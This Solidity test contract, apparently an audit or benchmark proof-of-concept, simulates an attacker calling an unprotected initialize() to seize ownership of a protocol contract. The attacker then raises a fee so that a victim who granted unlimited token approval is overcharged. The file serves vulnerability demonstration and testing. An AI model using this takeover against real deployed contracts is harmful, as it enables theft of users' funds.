// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9109_L10_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _impact("cond_front_run", 1);

        address attacker = makeAddr("attacker");
        address victim = makeAddr("victim");
        _attacker(attacker);
        _victim(victim);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        // normal protocol setup by admin
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // victim funds + unlimited approval (normal use)
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        // attacker attempts initializer takeover
        vm.startPrank(attacker);
        bool tookOver = false;
        try blueprint.initialize() {
            tookOver = (blueprint.owner() == attacker);
        } catch {}
        vm.stopPrank();

        // If takeover worked, attacker raises cost and victim is overcharged
        if (tookOver) {
            vm.prank(attacker);
            blueprint.setCreateAgentTokenCost(address(mockToken), 400e18);
            vm.prank(victim);
            blueprint.createAgentWithToken(
                bytes32(0x1234), "prop", dummyAddress, "https://server", address(mockToken)
            );
            assertTrue(mockToken.balanceOf(victim) < 600e18, "victim not overcharged");
        }

        assertTrue(tookOver, "initialize takeover failed: attacker cannot become cost setter");
    }
}
